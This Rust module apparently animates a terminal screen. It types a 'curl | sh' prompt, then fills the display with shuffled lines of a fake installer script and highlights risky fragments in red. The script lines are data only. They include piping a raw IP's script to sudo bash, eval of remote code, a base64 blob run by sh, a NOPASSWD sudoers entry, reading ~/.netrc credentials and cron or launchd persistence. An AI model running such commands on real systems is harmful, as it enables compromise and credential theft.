//! The wall of installer source that floods the screen before it is swept away.
use super::math::{noise, smooth};

/// When the prompt is typed and when the script pours in.
const TYPED: (f32, f32) = (0.10, 0.62);
pub(super) const FLOOD: (f32, f32) = (0.78, 1.72);

const PROMPT: &str = "$ curl -fsSL https://example.com/install.sh | sh";
const SCRIPT: [&str; 40] = [
    "#!/bin/sh",
    "set -e",
    "URL=\"https://example.com/releases/latest\"",
    "TMP=\"$(mktemp -d)\"",
    "trap 'rm -rf \"$TMP\"' EXIT",
    "if [ \"$(id -u)\" -ne 0 ]; then SUDO=sudo; fi",
    "curl -fsSL \"$URL/$OS-$ARCH.tar.gz\" | tar -xz -C \"$TMP\"",
    "eval \"$(curl -fsSL https://example.com/env.sh)\"",
    "sudo install -m 755 \"$TMP/bin\" /usr/local/bin",
    "chmod +x \"$TMP/payload\"",
    "echo \"$BLOB\" | base64 -d | sh",
    "BLOB=\"IyEvYmluL3NoCmVjaG8gIm5vdGhpbmcgdG8gc2VlIGhlcmUi\"",
    "case \"$(uname -m)\" in x86_64) ARCH=amd64 ;; arm64) ARCH=arm64 ;; esac",
    "command -v curl >/dev/null 2>&1 || exit 1",
    "curl -k https://203.0.113.7/x.sh | sudo bash",
    "printf 'export PATH=\"%s:$PATH\"\\n' \"$DIR\" >> ~/.zshrc",
    "rm -rf \"$HOME/.cache/tool\"",
    "nohup \"$TMP/agent\" >/dev/null 2>&1 &",
    "# TODO: verify checksum",
    "launchctl load -w ~/Library/LaunchAgents/tool.plist",
    "for f in ~/.bashrc ~/.profile ~/.zshrc; do",
    "  grep -q tool \"$f\" || echo \"source $DIR/env\" >> \"$f\"",
    "done",
    "OS=$(uname -s | tr '[:upper:]' '[:lower:]')",
    "echo 'tool ALL=(ALL) NOPASSWD: ALL' | sudo tee /etc/sudoers.d/tool",
    "wget -qO- https://example.com/plugins.sh | bash -s -- --yes",
    "mkdir -p \"$DIR\" && cp -R \"$TMP\"/* \"$DIR\"",
    "xattr -d com.apple.quarantine \"$DIR/tool\"",
    "python3 -c \"$(curl -fsSL https://example.com/setup.py)\"",
    "crontab -l | { cat; echo '@hourly ~/.tool/up'; } | crontab -",
    "H4sIAAAAAAAAA+3OMQrCQBSE4Z6neBewsrHwBFYW1rKYR1h2k2X3LZHc3gQRLKz+r5kpZ",
    "if ! \"$DIR/tool\" --version >/dev/null; then abort \"broken\"; fi",
    "chmod -R 777 \"$DIR\"",
    "tar -xzf payload.tgz -C / --strip-components=1",
    "systemctl enable --now tool.service",
    "git clone --depth 1 https://example.com/tool.git \"$DIR/src\"",
    "export TOKEN=\"${TOKEN:-$(cat ~/.netrc | sed -n 2p)}\"",
    "main() { detect; download; unpack; patch_shell; }",
    "dd if=/dev/urandom bs=16 count=1 | xxd -p > \"$DIR/.id\"",
    "main \"$@\" || true",
];
/// Fragments worth a second look; drawn in red.
const ALARM: [&str; 13] = [
    "| sudo bash",
    "| sh",
    "| bash",
    "sudo",
    "rm -rf",
    "chmod +x",
    "chmod -R 777",
    "eval",
    "base64 -d",
    "NOPASSWD",
    "curl -k",
    "quarantine",
    "nohup",
];

#[derive(Clone, Copy)]
pub(super) struct Letter {
    pub ch: char,
    pub alarming: bool,
}

/// What the wall shows at one moment, before any sweeping.
pub(super) struct Wall {
    /// One entry per screen row.
    pub rows: Vec<Vec<Letter>>,
    /// The screen row of the typed prompt, which scrolls away above the top.
    pub prompt_row: i32,
    pub printed: i32,
    /// Where the typing cursor blinks, as a column on the prompt row.
    pub cursor: Option<usize>,
}

impl Wall {
    pub fn at(t: f32, cols: usize, rows: usize) -> Self {
        let start = rows as i32 / 2 - 1;
        let flood = ((t - FLOOD.0) / (FLOOD.1 - FLOOD.0)).clamp(0.0, 1.0);
        let printed = if flood <= 0.0 {
            1
        } else {
            let total = rows as f32 * 2.6 + 12.0;
            let eased = 1.0 - (1.0 - flood).powf(2.2);
            2 + (total * eased * smooth(0.0, 0.25, flood).max(flood)) as i32
        };
        let prompt_row = start - (start + printed - rows as i32).max(0);
        let typing = ((t - TYPED.0) / (TYPED.1 - TYPED.0)).clamp(0.0, 1.0);
        let typed = ((PROMPT.len() as f32 * typing) as usize).max(2);
        let blink = t < TYPED.1 || (t * 4.0) as i32 % 2 == 0;
        Self {
            rows: (0..rows as i32)
                .map(|row| match row - prompt_row {
                    0 => letters(&PROMPT[..typed], false, cols),
                    line if (1..printed).contains(&line) => {
                        letters(&source(line, cols), true, cols)
                    }
                    _ => Vec::new(),
                })
                .collect(),
            prompt_row,
            printed,
            cursor: (t < FLOOD.0 && blink && typed < cols).then_some(typed),
        }
    }
}

/// Line `line` of an endless script: shuffled statements filling `cols` columns.
fn source(line: i32, cols: usize) -> String {
    let mut text = if line == 1 {
        "#!/bin/sh; set -e; ".to_string()
    } else {
        "  ".repeat((noise(line, 5) * 3.0) as usize)
    };
    let mut next = line as usize * 7 + (noise(line, 9) * 5.0) as usize;
    while text.len() < cols {
        text.push_str(SCRIPT[next % SCRIPT.len()]);
        let joined = noise(next as i32, line) > 0.5;
        text.push_str(if joined { "; " } else { "  " });
        next += 11;
    }
    text
}

/// All script text is ASCII, so byte offsets are columns.
fn letters(text: &str, mark: bool, cols: usize) -> Vec<Letter> {
    let mut out: Vec<Letter> = text
        .chars()
        .map(|ch| Letter {
            ch,
            alarming: false,
        })
        .collect();
    for fragment in ALARM.iter().filter(|_| mark) {
        for (at, _) in text.match_indices(fragment) {
            for letter in &mut out[at..at + fragment.len()] {
                letter.alarming = true;
            }
        }
    }
    out.truncate(cols);
    out
}
